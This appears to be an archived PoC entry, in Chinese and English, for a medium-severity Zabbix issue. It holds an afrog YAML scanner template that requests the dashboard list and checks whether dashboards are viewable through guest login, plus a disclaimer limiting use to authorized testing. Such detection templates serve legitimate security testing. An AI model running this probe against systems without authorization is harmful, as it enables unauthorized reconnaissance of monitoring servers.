---
title: 'zabbix-dashboards-access: Zabbix Dashboards Access'
cve: ''
severity: 中危
type: ''
vendor: zabbix
product: zabbix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zabbix-dashboards-access.yaml
biupoc_url: https://poc.biu.life/ti/nGjubRGP4yz2MG2nZs5RQU032p6n1O2wxmlVV-83QqDOdrBeVJLRTO8VRysUtkhaLE77PBb-0rCFDr4d
references:
- https://www.ddosi.org/afrog/
- https://www.scribd.com/document/750003702/nykaa
- https://www.reddit.com/r/zabbix/comments/1gu1d57/zabbix_dashboard_access/
- https://www.zabbix.com/documentation/4.0/en/manual/web_interface/frontend_sections/monitoring/dashboard
- https://www.zabbix.com/documentation/8.0/en/manual/web_interface/frontend_sections/dashboards
- https://www.zabbix.com/forum/zabbix-help/460443-how-to-give-access-to-simple-zabbix-users-to-host-scope-dashboards
- https://serverfault.com/questions/1129955/a-user-cannot-access-a-dashboard-on-zabbix-server-after-zabbix-upgrade-to-6-4
- https://www.zabbix.com/documentation/6.0/en/manual/config/visualization/host_screens
- https://www.zabbix.com/forum/zabbix-help/486909-zabbix-dashboards-availability-over-internet
- https://grafana.com/grafana/dashboards/13023-zabbix-server-dashboard/
---

# zabbix-dashboards-access: Zabbix Dashboards Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nGjubRGP4yz2MG2nZs5RQU032p6n1O2wxmlVV-83QqDOdrBeVJLRTO8VRysUtkhaLE77PBb-0rCFDr4d) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：zabbix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

View dashboard with guest login.

## PoC

```yaml
id: zabbix-dashboards-access

info:
  name: Zabbix Dashboards Access
  author: pussycat0x,vsh00t
  severity: medium
  verfied: true
  description: |-
    View dashboard with guest login.
  reference:
    - https://www.exploit-db.com/ghdb/5595
    - https://packetstormsecurity.com/files/163657/zabbix5x-sqlxss.txt
  tags: zabbix,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /zabbix/zabbix.php?action=dashboard.list
      headers:
        User-Agent: TNAS
    expression: |
      response.status == 200 && response.body.bcontains(b'Create dashboard') && response.body.bcontains(b'Zabbix SIA')
expression: r0()
```

独立文件：[`pocs/2025/2025_zabbix-dashboards-access-zabbix-dashboards-access.yaml`](../../pocs/2025/2025_zabbix-dashboards-access-zabbix-dashboards-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zabbix-dashboards-access.yaml
- https://www.ddosi.org/afrog/
- https://www.scribd.com/document/750003702/nykaa
- https://www.reddit.com/r/zabbix/comments/1gu1d57/zabbix_dashboard_access/
- https://www.zabbix.com/documentation/4.0/en/manual/web_interface/frontend_sections/monitoring/dashboard
- https://www.zabbix.com/documentation/8.0/en/manual/web_interface/frontend_sections/dashboards
- https://www.zabbix.com/forum/zabbix-help/460443-how-to-give-access-to-simple-zabbix-users-to-host-scope-dashboards
- https://serverfault.com/questions/1129955/a-user-cannot-access-a-dashboard-on-zabbix-server-after-zabbix-upgrade-to-6-4
- https://www.zabbix.com/documentation/6.0/en/manual/config/visualization/host_screens
- https://www.zabbix.com/forum/zabbix-help/486909-zabbix-dashboards-availability-over-internet
- https://grafana.com/grafana/dashboards/13023-zabbix-server-dashboard/
